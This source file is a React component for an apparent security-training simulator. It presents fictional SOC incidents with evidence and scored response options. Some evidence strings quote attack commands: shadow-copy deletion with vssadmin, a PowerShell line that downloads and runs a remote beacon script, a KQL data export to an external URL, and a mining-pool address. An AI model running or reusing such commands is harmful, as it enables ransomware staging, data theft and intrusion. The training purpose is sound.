// SHADOWXLAB - Tool Universe View
// Interactive security tool simulators with live incidents and consequence-driven actions

import React, { useState } from 'react';
import { useEnterprise } from '../EnterpriseContext';
import { Badge } from '@/components/ui/badge';
import { Button } from '@/components/ui/button';
import { cn } from '@/lib/utils';
import {
  Shield, Search, Activity, Eye, Lock, Cloud, FileCheck, Terminal, Wifi, Database,
  AlertTriangle, CheckCircle2, XCircle, ArrowLeft, ChevronRight, Clock, Zap
} from 'lucide-react';

// ── Incident data for each tool ──────────────────────────────────────────
interface ToolIncident {
  id: string;
  title: string;
  severity: 'critical' | 'high' | 'medium' | 'low';
  description: string;
  evidence: string[];
  actions: {
    label: string;
    isOptimal: boolean;
    outcome: string;
    metricChanges: Record<string, number>;
  }[];
}

interface InteractiveTool {
  name: string;
  category: string;
  description: string;
  icon: typeof Shield;
  color: string;
  incidents: ToolIncident[];
}

const INTERACTIVE_TOOLS: InteractiveTool[] = [
  {
    name: 'Microsoft Sentinel',
    category: 'SIEM',
    description: 'Cloud-native SIEM — KQL hunting, incident investigation, automated playbooks',
    icon: Search,
    color: 'text-blue-400',
    incidents: [
      {
        id: 'SENT-001',
        title: 'Suspicious KQL: Mass Data Export Detected',
        severity: 'critical',
        description: 'Analytic rule triggered: A service account executed a KQL query exporting 2.3M rows from SecurityEvent table to an external blob storage. Query pattern matches known exfiltration TTP.',
        evidence: [
          'KQL: SecurityEvent | where TimeGenerated > ago(7d) | project * | export to "https://ext-blob.z13.web.core.windows.net"',
          'Source IP: 10.0.4.88 (Jump Server)',
          'Account: svc-analytics@corp.local (Service Account)',
          'Time: 02:47 AM IST — Outside business hours',
          'Data volume: 2.3 million rows, ~4.2 GB',
        ],
        actions: [
          { label: 'Isolate account & investigate', isOptimal: true, outcome: 'Account disabled immediately. Investigation reveals compromised service account credentials sold on dark web. Data export blocked at proxy.', metricChanges: { riskScore: -8, reputationScore: 2, complianceStatus: 5 } },
          { label: 'Create incident, assign to L2', isOptimal: false, outcome: 'Incident created but 4-hour delay allows continued exfiltration. Additional 1.8M records exported before L2 responds.', metricChanges: { riskScore: 12, financialImpact: 15, legalExposure: 10 } },
          { label: 'Suppress alert as false positive', isOptimal: false, outcome: 'CRITICAL ERROR: Alert suppressed. Attacker exfiltrates entire SecurityEvent table over 48 hours. Data breach notification required under DPDP Act.', metricChanges: { riskScore: 25, reputationScore: -20, legalExposure: 30, financialImpact: 25 } },
        ],
      },
      {
        id: 'SENT-002',
        title: 'Brute Force Detected via Watchlist Match',
        severity: 'high',
        description: 'Sentinel watchlist correlation: IP 185.220.101.42 (known Tor exit node) attempted 847 sign-in failures against 12 executive accounts in 15 minutes.',
        evidence: [
          'Watchlist: ThreatIntel-TorExitNodes matched',
          'Failed sign-ins: 847 in 15 minutes',
          'Target accounts: C-suite and VP-level (12 unique)',
          'Geographic anomaly: Source in Romania, targets in India',
          'MFA status: 3 accounts lack MFA enforcement',
        ],
        actions: [
          { label: 'Block IP, enforce MFA on all targets, alert SOC', isOptimal: true, outcome: 'IP blocked at firewall. MFA enforced on 3 vulnerable accounts. SOC notified for continued monitoring. No successful logins detected.', metricChanges: { riskScore: -5, complianceStatus: 3 } },
          { label: 'Block IP only', isOptimal: false, outcome: 'IP blocked but attacker pivots to new IP within 30 minutes. One account without MFA is compromised via credential stuffing.', metricChanges: { riskScore: 8, reputationScore: -5 } },
          { label: 'Monitor only — no action', isOptimal: false, outcome: 'Attacker successfully compromises CFO account. BEC attack launched, resulting in fraudulent wire transfer of ₹12L.', metricChanges: { riskScore: 18, financialImpact: 20, reputationScore: -15 } },
        ],
      },
    ],
  },
  {
    name: 'Microsoft Defender XDR',
    category: 'XDR',
    description: 'Extended detection and response — attack timeline, alert correlation, automated investigation',
    icon: Shield,
    color: 'text-emerald-400',
    incidents: [
      {
        id: 'DEF-001',
        title: 'Ransomware Pre-Encryption Activity',
        severity: 'critical',
        description: 'Defender XDR automated investigation detected ransomware staging: Volume Shadow Copy deletion, PowerShell encoded commands downloading Cobalt Strike beacon, and lateral movement via PsExec across 8 endpoints.',
        evidence: [
          'vssadmin.exe delete shadows /all /quiet — executed on SRV-FILE01',
          'PowerShell -EncodedCommand (decoded: IEX(New-Object Net.WebClient).DownloadString("http://45.76.x.x/beacon.ps1"))',
          'PsExec lateral movement to: WS-HR01, WS-FIN03, SRV-DB01, SRV-APP02 + 4 more',
          'C2 beacon interval: 60s to 45.76.x.x:443',
          'Time to ransomware deployment estimated: 2-4 hours',
        ],
        actions: [
          { label: 'Network isolate all 8 endpoints + block C2', isOptimal: true, outcome: 'All endpoints isolated within 3 minutes. C2 IP blocked at firewall and proxy. Cobalt Strike beacon neutralized. Forensic image preserved for investigation.', metricChanges: { riskScore: -10, systemStability: 5, reputationScore: 3 } },
          { label: 'Isolate only the initial endpoint', isOptimal: false, outcome: 'Initial endpoint isolated but lateral movement already completed. Ransomware deploys on 5 of 8 endpoints. 340 files encrypted including financial databases.', metricChanges: { riskScore: 20, financialImpact: 25, systemStability: -20 } },
          { label: 'Run automated investigation only', isOptimal: false, outcome: 'Automated investigation takes 45 minutes. By completion, ransomware fully deployed across all 8 endpoints. Business operations halted for 72 hours.', metricChanges: { riskScore: 30, financialImpact: 35, systemStability: -30, reputationScore: -25 } },
        ],
      },
      {
        id: 'DEF-002',
        title: 'Suspicious Email Attachment Chain',
        severity: 'high',
        description: 'Defender for Office 365 flagged email to finance team with macro-enabled Excel. Detonation sandbox detected: macro downloads second-stage payload, creates scheduled task for persistence.',
        evidence: [
          'Email from: vendor-invoice@g00gle-docs.com (typosquatting)',
          'Attachment: Q4_Invoice_Final_v2.xlsm (macro-enabled)',
          'Sandbox detonation: Creates scheduled task "WindowsUpdate" running every 4 hours',
          'Payload callback: hxxps://cdn-update[.]cloudfront[.]net/config.exe',
          'Recipients: 5 finance team members, 2 opened attachment',
        ],
        actions: [
          { label: 'Quarantine email + remediate opened endpoints', isOptimal: true, outcome: 'Email purged from all 5 mailboxes. 2 endpoints that opened attachment isolated and cleaned. Scheduled task removed. No data exfiltration confirmed.', metricChanges: { riskScore: -5, complianceStatus: 2 } },
          { label: 'Quarantine email only', isOptimal: false, outcome: 'Email removed but 2 endpoints already compromised. Scheduled task persists and re-downloads payload after 4 hours. Keylogger captures banking credentials.', metricChanges: { riskScore: 10, financialImpact: 12 } },
          { label: 'Mark as spam and ignore', isOptimal: false, outcome: 'Attack succeeds. Attacker gains persistent access to finance network. Over 2 weeks, BEC fraud results in ₹45L loss before detection.', metricChanges: { riskScore: 22, financialImpact: 30, reputationScore: -18, legalExposure: 15 } },
        ],
      },
    ],
  },
  {
    name: 'Microsoft Entra ID',
    category: 'IAM',
    description: 'Identity and access management — Conditional Access, MFA, risky sign-ins, identity protection',
    icon: Lock,
    color: 'text-violet-400',
    incidents: [
      {
        id: 'ENTRA-001',
        title: 'Impossible Travel: CFO Account',
        severity: 'critical',
        description: 'Entra Identity Protection flagged impossible travel: CFO account authenticated from Mumbai at 10:15 AM and from Lagos, Nigeria at 10:22 AM. Session tokens are active from both locations.',
        evidence: [
          'User: cfo@shadowxcorp.com (Priya Sharma)',
          'Sign-in 1: Mumbai, India — 10:15 AM — Device: LAPTOP-CFO01 (Compliant)',
          'Sign-in 2: Lagos, Nigeria — 10:22 AM — Device: Unknown, Browser: Tor Browser',
          'Risk Level: High (Identity Protection)',
          'Active sessions: 2 concurrent from different continents',
          'Recent mailbox rules: Auto-forward to external Gmail created 10:25 AM',
        ],
        actions: [
          { label: 'Revoke all sessions + force MFA re-auth + remove mail rule', isOptimal: true, outcome: 'All sessions terminated. CFO re-authenticates via MFA from known device. Malicious mail forward rule removed. 3 emails already forwarded — contained board meeting agenda (non-critical).', metricChanges: { riskScore: -8, complianceStatus: 3, reputationScore: 2 } },
          { label: 'Revoke Nigerian session only', isOptimal: false, outcome: 'Nigerian session revoked but attacker had already created OAuth app consent. Persistent access maintained via rogue app. 48 hours of email exfiltration before detection.', metricChanges: { riskScore: 15, legalExposure: 12, reputationScore: -10 } },
          { label: 'Send password reset email', isOptimal: false, outcome: 'Password reset email intercepted by attacker via active session. Attacker resets password first, locks out legitimate CFO. Full mailbox compromise for 6 hours.', metricChanges: { riskScore: 22, financialImpact: 18, legalExposure: 20, reputationScore: -15 } },
        ],
      },
      {
        id: 'ENTRA-002',
        title: 'Conditional Access Bypass Attempt',
        severity: 'medium',
        description: 'Multiple users authenticating via legacy protocol (IMAP) bypassing Conditional Access MFA requirement. 23 accounts affected across HR and Legal departments.',
        evidence: [
          'Protocol: IMAP/POP3 (legacy authentication)',
          'Accounts affected: 23 (HR: 14, Legal: 9)',
          'CA Policy: "Require MFA for all users" — bypassed via legacy auth exception',
          'Sign-in locations: Mix of expected and anomalous',
          'Duration: Pattern ongoing for 72+ hours',
        ],
        actions: [
          { label: 'Block legacy auth + force modern auth migration', isOptimal: true, outcome: 'Legacy authentication blocked. All 23 users migrated to Outlook modern auth within 4 hours. CA policy gap closed. No evidence of credential abuse detected.', metricChanges: { riskScore: -6, complianceStatus: 5 } },
          { label: 'Investigate individual accounts', isOptimal: false, outcome: 'Investigation reveals 4 accounts were already compromised via credential stuffing through IMAP. Attacker had read access to HR salary data.', metricChanges: { riskScore: 8, legalExposure: 10, employeeMorale: -5 } },
          { label: 'Add exception to policy and monitor', isOptimal: false, outcome: 'Exception added, perpetuating the vulnerability. Within 1 week, targeted password spray attack compromises 7 more accounts via IMAP.', metricChanges: { riskScore: 15, complianceStatus: -10, legalExposure: 12 } },
        ],
      },
    ],
  },
  {
    name: 'Microsoft Purview',
    category: 'DLP',
    description: 'Data governance & compliance — DLP policies, sensitivity labels, data catalog, activity explorer',
    icon: Eye,
    color: 'text-amber-400',
    incidents: [
      {
        id: 'PUR-001',
        title: 'Sensitivity Label Override: Board Documents',
        severity: 'critical',
        description: 'Purview Activity Explorer detected: User downgraded sensitivity label on 47 board meeting documents from "Highly Confidential" to "Internal" and shared via external OneDrive link.',
        evidence: [
          'User: rajesh.kumar@shadowxcorp.com (Board Secretary)',
          'Action: Label downgrade Highly Confidential → Internal (47 documents)',
          'Justification provided: "Sharing with external auditor" — no audit engagement on record',
          'External link: OneDrive anonymous link created, accessed 3 times from IP in China',
          'Document content: M&A plans, financial projections, executive compensation',
        ],
        actions: [
          { label: 'Revoke link + re-label + escalate to Legal', isOptimal: true, outcome: 'External link revoked immediately. Documents re-labeled. Legal investigation reveals user was approached by competitor. Criminal referral initiated. Data exposure limited to 3 accesses.', metricChanges: { riskScore: -5, complianceStatus: 5, legalExposure: -3 } },
          { label: 'Re-label documents only', isOptimal: false, outcome: 'Documents re-labeled but external link remains active for 12 more hours. Documents downloaded 8 more times. M&A plans leaked to competitor, deal falls through.', metricChanges: { riskScore: 15, financialImpact: 25, reputationScore: -20 } },
          { label: 'Log and review during next audit cycle', isOptimal: false, outcome: 'No immediate action. Competitor uses leaked M&A data to outbid on acquisition. ₹200Cr deal lost. SEBI investigation opened for insider trading.', metricChanges: { riskScore: 30, financialImpact: 35, legalExposure: 30, reputationScore: -25 } },
        ],
      },
      {
        id: 'PUR-002',
        title: 'DLP Policy Match: PII in Teams Chat',
        severity: 'high',
        description: 'DLP policy detected Aadhaar numbers and PAN card details shared in a public Teams channel by customer support team. 156 customer records exposed.',
        evidence: [
          'Channel: #customer-support (public, 340 members)',
          'Data type: Aadhaar (86 instances), PAN (70 instances)',
          'Posted by: 3 support agents over 5 days',
          'Reason: "Faster resolution — email too slow"',
          'DPDP Act applicability: Yes — personal data of data principals',
        ],
        actions: [
          { label: 'Delete messages + retrain team + file DPDP report', isOptimal: true, outcome: 'Messages purged. Support agents given mandatory privacy training. DPDP breach notification filed within 72 hours. Process updated to use secure ticketing system.', metricChanges: { riskScore: -4, complianceStatus: 5, employeeMorale: -2 } },
          { label: 'Delete messages only', isOptimal: false, outcome: 'Messages deleted but behavior continues in DMs. 2 weeks later, larger PII leak discovered. DPDP notification deadline missed — penalty applicable.', metricChanges: { riskScore: 10, legalExposure: 15, complianceStatus: -8 } },
          { label: 'Warn agents verbally', isOptimal: false, outcome: 'No technical controls added. Behavior persists. Customer files RTI complaint. Media coverage of PII leak damages brand. DPDP Board imposes ₹50L penalty.', metricChanges: { riskScore: 20, financialImpact: 18, reputationScore: -15, legalExposure: 20 } },
        ],
      },
    ],
  },
  {
    name: 'SOC Dashboard',
    category: 'SOC',
    description: 'Enterprise SOC operations — live alert queue, SIEM correlation, shift handoff management',
    icon: Activity,
    color: 'text-red-400',
    incidents: [
      {
        id: 'SOC-001',
        title: 'Alert Fatigue: 2,847 Unreviewed Alerts',
        severity: 'high',
        description: 'SOC alert queue has 2,847 unreviewed alerts. Oldest alert is 96 hours old. L1 analysts report 73% false positive rate. SLA breach imminent on 12 high-severity alerts.',
        evidence: [
          'Queue depth: 2,847 (Critical: 12, High: 89, Medium: 456, Low: 2,290)',
          'Oldest unreviewed: 96 hours (SLA: 24 hours for High)',
          'False positive rate: 73% (target: <30%)',
          'L1 analyst count: 3 (recommended: 6 for this volume)',
          'Top noise sources: Firewall rule FW-ALLOW-ALL (1,890 alerts)',
        ],
        actions: [
          { label: 'Tune noisy rule + auto-close known FPs + prioritize criticals', isOptimal: true, outcome: 'FW-ALLOW-ALL rule tuned, eliminating 1,890 false positives. Auto-close rules added for known FP patterns. 12 critical alerts triaged within 2 hours. Queue reduced to 340.', metricChanges: { riskScore: -8, systemStability: 5, employeeMorale: 5 } },
          { label: 'Hire more L1 analysts', isOptimal: false, outcome: 'Hiring takes 6-8 weeks. Meanwhile, critical ransomware alert buried in queue is missed. Ransomware deploys on 3 servers before manual detection.', metricChanges: { riskScore: 12, systemStability: -10, financialImpact: 15 } },
          { label: 'Bulk close all alerts older than 48 hours', isOptimal: false, outcome: 'CRITICAL: 4 genuine critical alerts bulk-closed including active APT campaign. Attacker maintains persistent access for 3 more weeks undetected.', metricChanges: { riskScore: 25, reputationScore: -15, financialImpact: 20, legalExposure: 15 } },
        ],
      },
    ],
  },
  {
    name: 'GRC Suite',
    category: 'GRC',
    description: 'Risk Register, Compliance Dashboard, DPDP workflow, CERT-In reporting',
    icon: FileCheck,
    color: 'text-teal-400',
    incidents: [
      {
        id: 'GRC-001',
        title: 'CERT-In 6-Hour Reporting Deadline',
        severity: 'critical',
        description: 'Confirmed data breach affecting 10,000+ customer records. CERT-In mandatory reporting deadline: 6 hours from detection. 4.5 hours remaining. Report template incomplete.',
        evidence: [
          'Breach type: Unauthorized access to customer database',
          'Records affected: 10,247 (PII including Aadhaar-linked data)',
          'Detection time: 1.5 hours ago',
          'CERT-In deadline: 6 hours from detection (4.5 hours remaining)',
          'Report status: Template 40% complete — missing technical IOCs and remediation steps',
          'DPDP Act: Mandatory notification to Data Protection Board also required',
        ],
        actions: [
          { label: 'Complete report + file with CERT-In + notify DPB', isOptimal: true, outcome: 'Report completed with SOC input within 2 hours. Filed with CERT-In (2.5 hours before deadline). DPB notification initiated. Regulatory compliance maintained.', metricChanges: { riskScore: -5, complianceStatus: 8, legalExposure: -5 } },
          { label: 'File partial report to meet deadline', isOptimal: false, outcome: 'Partial report filed. CERT-In requests additional details within 24 hours. Scramble to compile information. DPB notification delayed.', metricChanges: { riskScore: 3, complianceStatus: -3, legalExposure: 5 } },
          { label: 'Delay report until investigation complete', isOptimal: false, outcome: 'CERT-In 6-hour deadline missed. Regulatory penalty of ₹5L imposed. Media reports on delayed disclosure. DPB issues show-cause notice.', metricChanges: { riskScore: 18, financialImpact: 12, legalExposure: 20, reputationScore: -12, complianceStatus: -15 } },
        ],
      },
    ],
  },
  {
    name: 'Network Monitor',
    category: 'NOC',
    description: 'Real-time infrastructure health, uptime tracking, outage management',
    icon: Wifi,
    color: 'text-cyan-400',
    incidents: [
      {
        id: 'NOC-001',
        title: 'Core Switch Flapping — Multi-Site Impact',
        severity: 'critical',
        description: 'Core switch at primary data center showing interface flapping on 4 uplink ports. 340 users experiencing intermittent connectivity. VoIP and video conferencing completely down.',
        evidence: [
          'Device: CORE-SW01 (Cisco Nexus 9000)',
          'Flapping interfaces: Eth1/1 through Eth1/4 (uplinks to distribution layer)',
          'Impact: 340 users, VoIP down, video conferencing down',
          'Duration: Started 45 minutes ago, occurring every 2-3 minutes',
          'Last change: Firmware update applied 2 hours ago (NX-OS 10.3.1 → 10.3.2)',
        ],
        actions: [
          { label: 'Rollback firmware + failover to redundant switch', isOptimal: true, outcome: 'Firmware rolled back to 10.3.1. Interfaces stabilize within 5 minutes. Redundant path confirmed. Root cause: Known bug in 10.3.2 affecting STP convergence.', metricChanges: { riskScore: -5, systemStability: 8, employeeMorale: 3 } },
          { label: 'Restart affected interfaces', isOptimal: false, outcome: 'Interfaces restarted but flapping resumes after 10 minutes. Issue persists for 4 more hours until vendor support identifies firmware bug. Major productivity loss.', metricChanges: { riskScore: 5, systemStability: -8, employeeMorale: -5, financialImpact: 8 } },
          { label: 'Open vendor support ticket and wait', isOptimal: false, outcome: 'Vendor response SLA: 4 hours. Meanwhile, full outage escalates to business-critical. CEO intervention required. Recovery takes 6 hours total.', metricChanges: { riskScore: 12, systemStability: -15, employeeMorale: -10, financialImpact: 15, reputationScore: -5 } },
        ],
      },
    ],
  },
  {
    name: 'IAM Console',
    category: 'IAM',
    description: 'Account management, access reviews, privilege monitoring, MFA enforcement',
    icon: Lock,
    color: 'text-orange-400',
    incidents: [
      {
        id: 'IAM-001',
        title: 'Orphaned Admin Accounts Discovered',
        severity: 'high',
        description: 'Quarterly access review reveals 14 active admin accounts belonging to terminated employees. 3 accounts show recent login activity.',
        evidence: [
          'Orphaned admin accounts: 14 total',
          'Accounts with recent activity (last 30 days): 3',
          'Most recent login: 2 days ago — former IT admin (terminated 4 months ago)',
          'Permissions: Domain Admin, Exchange Admin, Azure Global Admin',
          'HR termination records: All 14 marked "terminated" 1-8 months ago',
          'Offboarding process: No automated deprovisioning workflow',
        ],
        actions: [
          { label: 'Disable all 14 + audit 3 active + implement auto-deprovision', isOptimal: true, outcome: 'All 14 accounts disabled immediately. Forensic audit of 3 active accounts shows: 1 was VPN access from former employee (no malicious activity), 2 were service accounts misattributed. Auto-deprovisioning workflow created with HR system integration.', metricChanges: { riskScore: -10, complianceStatus: 8, legalExposure: -5 } },
          { label: 'Disable accounts only', isOptimal: false, outcome: 'Accounts disabled but no process change. Next quarter, 8 more orphaned accounts discovered. Root cause (no offboarding automation) persists.', metricChanges: { riskScore: -3, complianceStatus: 2 } },
          { label: 'Schedule for next change window', isOptimal: false, outcome: 'Delay of 2 weeks. Former employee uses active account to download customer database "as leverage" for wrongful termination lawsuit. Data breach confirmed.', metricChanges: { riskScore: 20, legalExposure: 18, reputationScore: -12, financialImpact: 10 } },
        ],
      },
    ],
  },
  {
    name: 'Cloud Security',
    category: 'Cloud',
    description: 'AWS/Azure resource monitoring, misconfiguration detection, cost tracking',
    icon: Cloud,
    color: 'text-sky-400',
    incidents: [
      {
        id: 'CLOUD-001',
        title: 'Crypto Mining on Production Azure VMs',
        severity: 'critical',
        description: 'Azure Defender alert: 4 production VMs showing 98-100% CPU utilization for 72+ hours. Process analysis reveals XMRig cryptocurrency miner installed. Monthly Azure bill spiked from ₹8L to ₹32L.',
        evidence: [
          'VMs affected: PROD-WEB01 through PROD-WEB04',
          'CPU utilization: 98-100% sustained for 72+ hours',
          'Process: xmrig.exe running as SYSTEM via scheduled task',
          'Entry vector: Exposed RDP port (3389) with weak credentials',
          'Cost impact: ₹24L additional Azure charges this month',
          'Mining pool: pool.minexmr.com:4444',
        ],
        actions: [
          { label: 'Kill miners + close RDP + rotate creds + claim Azure credits', isOptimal: true, outcome: 'Mining processes terminated. RDP access replaced with Azure Bastion. All VM credentials rotated. Azure support contacted — ₹18L in fraudulent charges credited back. NSG rules hardened.', metricChanges: { riskScore: -8, financialImpact: -5, systemStability: 8, complianceStatus: 3 } },
          { label: 'Reimage VMs and close RDP', isOptimal: false, outcome: 'VMs reimaged (4 hours downtime). RDP closed. But credentials not rotated — attacker re-enters via SSH key left on another VM. Mining resumes 48 hours later.', metricChanges: { riskScore: 5, systemStability: -5, financialImpact: 10 } },
          { label: 'Scale VMs to handle the load', isOptimal: false, outcome: 'CRITICAL MISTAKE: Scaling VMs to accommodate mining workload. Azure bill reaches ₹65L before finance flags the anomaly. IT Director faces disciplinary action.', metricChanges: { riskScore: 20, financialImpact: 30, employeeMorale: -10, reputationScore: -8 } },
        ],
      },
    ],
  },
];

const severityColors: Record<string, string> = {
  critical: 'text-red-400 bg-red-500/10 border-red-500/30',
  high: 'text-orange-400 bg-orange-500/10 border-orange-500/30',
  medium: 'text-amber-400 bg-amber-500/10 border-amber-500/30',
  low: 'text-blue-400 bg-blue-500/10 border-blue-500/30',
};

export const ToolUniverseView: React.FC = () => {
  const { dispatch, logConsequence } = useEnterprise();
  const [selectedTool, setSelectedTool] = useState<InteractiveTool | null>(null);
  const [selectedIncident, setSelectedIncident] = useState<ToolIncident | null>(null);
  const [actionResult, setActionResult] = useState<{ action: typeof INTERACTIVE_TOOLS[0]['incidents'][0]['actions'][0]; incident: ToolIncident } | null>(null);
  const [resolvedIncidents, setResolvedIncidents] = useState<Set<string>>(new Set());

  const handleAction = (action: typeof INTERACTIVE_TOOLS[0]['incidents'][0]['actions'][0], incident: ToolIncident) => {
    setActionResult({ action, incident });
    setResolvedIncidents(prev => new Set(prev).add(incident.id));

    // Dispatch metric changes to enterprise state
    dispatch({
      type: 'UPDATE_METRICS',
      payload: action.metricChanges,
    });

    // Log consequence
    logConsequence({
      triggeredBy: `${incident.id}: ${action.label}`,
      description: action.outcome,
      metricDeltas: action.metricChanges,
      affectedDepartments: ['SOC', 'IT', 'Management'],
      cascadeEffects: [],
      isReversible: false,
    });
  };

  // ── Incident detail view ──────────────────────────────────────────
  if (actionResult) {
    const { action, incident } = actionResult;
    return (
      <div className="p-6 overflow-y-auto h-full space-y-4">
        <Button variant="ghost" size="sm" onClick={() => { setActionResult(null); setSelectedIncident(null); }}>
          <ArrowLeft className="w-4 h-4 mr-2" /> Back to Incident
        </Button>

        <div className={cn('p-4 rounded-xl border', action.isOptimal ? 'border-emerald-500/30 bg-emerald-500/5' : 'border-destructive/30 bg-destructive/5')}>
          <div className="flex items-center gap-2 mb-2">
            {action.isOptimal ? <CheckCircle2 className="w-5 h-5 text-emerald-400" /> : <XCircle className="w-5 h-5 text-destructive" />}
            <span className={cn('text-sm font-bold', action.isOptimal ? 'text-emerald-400' : 'text-destructive')}>
              {action.isOptimal ? 'OPTIMAL RESPONSE' : 'SUBOPTIMAL RESPONSE'}
            </span>
          </div>
          <p className="text-xs font-semibold mb-2">{action.label}</p>
          <p className="text-xs text-muted-foreground leading-relaxed">{action.outcome}</p>
        </div>

        <div className="p-4 rounded-xl border border-border/50 bg-card/30">
          <h3 className="text-xs font-bold mb-3 uppercase tracking-wider text-muted-foreground">Impact on Enterprise Metrics</h3>
          <div className="grid grid-cols-2 gap-2">
            {Object.entries(action.metricChanges).map(([key, val]) => (
              <div key={key} className="flex items-center justify-between p-2 rounded-lg bg-secondary/20 text-xs">
                <span className="text-muted-foreground capitalize">{key.replace(/([A-Z])/g, ' $1').trim()}</span>
                <span className={cn('font-mono font-bold', val > 0 && key !== 'complianceStatus' && key !== 'systemStability' && key !== 'reputationScore' && key !== 'employeeMorale'
                  ? 'text-destructive' : val < 0 && (key === 'complianceStatus' || key === 'systemStability' || key === 'reputationScore' || key === 'employeeMorale')
                  ? 'text-destructive' : 'text-emerald-400')}>
                  {val > 0 ? '+' : ''}{val}
                </span>
              </div>
            ))}
          </div>
        </div>

        <Button variant="outline" size="sm" onClick={() => { setActionResult(null); setSelectedIncident(incident); }}>
          <Zap className="w-3 h-3 mr-1" /> Retry with Different Action
        </Button>
      </div>
    );
  }

  // ── Incident investigation view ────────────────────────────────────
  if (selectedIncident) {
    const isResolved = resolvedIncidents.has(selectedIncident.id);
    return (
      <div className="p-6 overflow-y-auto h-full space-y-4">
        <Button variant="ghost" size="sm" onClick={() => setSelectedIncident(null)}>
          <ArrowLeft className="w-4 h-4 mr-2" /> Back to {selectedTool?.name}
        </Button>

        <div className="flex items-center gap-3">
          <Badge className={cn('text-[10px]', severityColors[selectedIncident.severity])}>
            {selectedIncident.severity.toUpperCase()}
          </Badge>
          <span className="text-xs font-mono text-muted-foreground">{selectedIncident.id}</span>
          {isResolved && <Badge variant="outline" className="text-[10px] text-emerald-400 border-emerald-400/30">Resolved</Badge>}
        </div>

        <h2 className="text-lg font-bold">{selectedIncident.title}</h2>
        <p className="text-xs text-muted-foreground leading-relaxed">{selectedIncident.description}</p>

        {/* Evidence */}
        <div className="p-4 rounded-xl border border-border/50 bg-card/30">
          <h3 className="text-xs font-bold mb-3 uppercase tracking-wider text-muted-foreground flex items-center gap-2">
            <Search className="w-3 h-3" /> Evidence & Indicators
          </h3>
          <div className="space-y-2">
            {selectedIncident.evidence.map((e, i) => (
              <div key={i} className="flex items-start gap-2 text-xs">
                <ChevronRight className="w-3 h-3 mt-0.5 text-primary flex-shrink-0" />
                <code className="text-muted-foreground font-mono text-[11px] leading-relaxed break-all">{e}</code>
              </div>
            ))}
          </div>
        </div>

        {/* Actions */}
        <div>
          <h3 className="text-xs font-bold mb-3 uppercase tracking-wider text-muted-foreground flex items-center gap-2">
            <Zap className="w-3 h-3" /> Response Actions
          </h3>
          <div className="space-y-2">
            {selectedIncident.actions.map((action, i) => (
              <button
                key={i}
                onClick={() => handleAction(action, selectedIncident)}
                className="w-full text-left p-3 rounded-lg border border-border/50 bg-card/20 hover:border-primary/40 hover:bg-primary/5 transition-all group"
              >
                <div className="flex items-center justify-between">
                  <span className="text-xs font-semibold group-hover:text-primary transition-colors">{action.label}</span>
                  <ChevronRight className="w-4 h-4 text-muted-foreground group-hover:text-primary transition-colors" />
                </div>
              </button>
            ))}
          </div>
        </div>
      </div>
    );
  }

  // ── Tool detail view (incident list) ───────────────────────────────
  if (selectedTool) {
    return (
      <div className="p-6 overflow-y-auto h-full space-y-4">
        <Button variant="ghost" size="sm" onClick={() => setSelectedTool(null)}>
          <ArrowLeft className="w-4 h-4 mr-2" /> Back to Tool Universe
        </Button>

        <div className="flex items-center gap-3 mb-2">
          {React.createElement(selectedTool.icon, { className: cn('w-6 h-6', selectedTool.color) })}
          <div>
            <h1 className="text-xl font-bold">{selectedTool.name}</h1>
            <p className="text-xs text-muted-foreground">{selectedTool.description}</p>
          </div>
        </div>

        <div className="flex items-center gap-2 mb-4">
          <Badge variant="outline" className="text-[10px]">{selectedTool.category}</Badge>
          <span className="text-[10px] text-muted-foreground">
            {selectedTool.incidents.length} active incident{selectedTool.incidents.length !== 1 ? 's' : ''}
          </span>
        </div>

        <h3 className="text-xs font-bold uppercase tracking-wider text-muted-foreground flex items-center gap-2">
          <AlertTriangle className="w-3 h-3" /> Active Incidents — Investigate & Respond
        </h3>

        <div className="space-y-3">
          {selectedTool.incidents.map(incident => {
            const isResolved = resolvedIncidents.has(incident.id);
            return (
              <button
                key={incident.id}
                onClick={() => setSelectedIncident(incident)}
                className={cn(
                  'w-full text-left p-4 rounded-xl border transition-all group',
                  isResolved
                    ? 'border-emerald-500/20 bg-emerald-500/5'
                    : 'border-border/50 bg-card/30 hover:border-primary/30'
                )}
              >
                <div className="flex items-center justify-between mb-2">
                  <div className="flex items-center gap-2">
                    <Badge className={cn('text-[10px]', severityColors[incident.severity])}>
                      {incident.severity.toUpperCase()}
                    </Badge>
                    <span className="text-[10px] font-mono text-muted-foreground">{incident.id}</span>
                    {isResolved && <CheckCircle2 className="w-3 h-3 text-emerald-400" />}
                  </div>
                  <ChevronRight className="w-4 h-4 text-muted-foreground group-hover:text-primary" />
                </div>
                <h4 className="text-sm font-semibold mb-1 group-hover:text-primary transition-colors">{incident.title}</h4>
                <p className="text-[11px] text-muted-foreground line-clamp-2">{incident.description}</p>
                <div className="flex items-center gap-3 mt-2 text-[10px] text-muted-foreground">
                  <span className="flex items-center gap-1"><Clock className="w-3 h-3" /> {incident.actions.length} response options</span>
                  <span className="flex items-center gap-1"><Search className="w-3 h-3" /> {incident.evidence.length} evidence items</span>
                </div>
              </button>
            );
          })}
        </div>
      </div>
    );
  }

  // ── Tool grid (main view) ─────────────────────────────────────────
  const totalIncidents = INTERACTIVE_TOOLS.reduce((sum, t) => sum + t.incidents.length, 0);
  const resolvedCount = resolvedIncidents.size;

  return (
    <div className="p-6 overflow-y-auto h-full space-y-6">
      <div>
        <h1 className="text-xl font-bold mb-1">Tool Universe</h1>
        <p className="text-xs text-muted-foreground">
          Interactive security tool simulators — investigate real incidents, take actions, see consequences
        </p>
      </div>

      {/* Progress bar */}
      <div className="flex items-center gap-3">
        <div className="flex-1 h-2 bg-secondary rounded-full overflow-hidden">
          <div className="h-full bg-primary rounded-full transition-all" style={{ width: `${(resolvedCount / totalIncidents) * 100}%` }} />
        </div>
        <span className="text-xs font-mono text-muted-foreground">{resolvedCount}/{totalIncidents} resolved</span>
      </div>

      {/* Tool grid */}
      <div className="grid grid-cols-2 lg:grid-cols-3 gap-3">
        {INTERACTIVE_TOOLS.map(tool => {
          const Icon = tool.icon;
          const toolResolved = tool.incidents.filter(i => resolvedIncidents.has(i.id)).length;
          const hasCritical = tool.incidents.some(i => i.severity === 'critical' && !resolvedIncidents.has(i.id));

          return (
            <button
              key={tool.name}
              onClick={() => setSelectedTool(tool)}
              className="text-left p-4 rounded-xl border border-border/50 bg-card/30 hover:border-primary/30 transition-all group"
            >
              <div className="flex items-center gap-2 mb-2">
                <Icon className={cn('w-5 h-5', tool.color)} />
                <span className="text-sm font-semibold group-hover:text-primary transition-colors">{tool.name}</span>
              </div>
              <p className="text-[11px] text-muted-foreground mb-3 leading-relaxed line-clamp-2">{tool.description}</p>
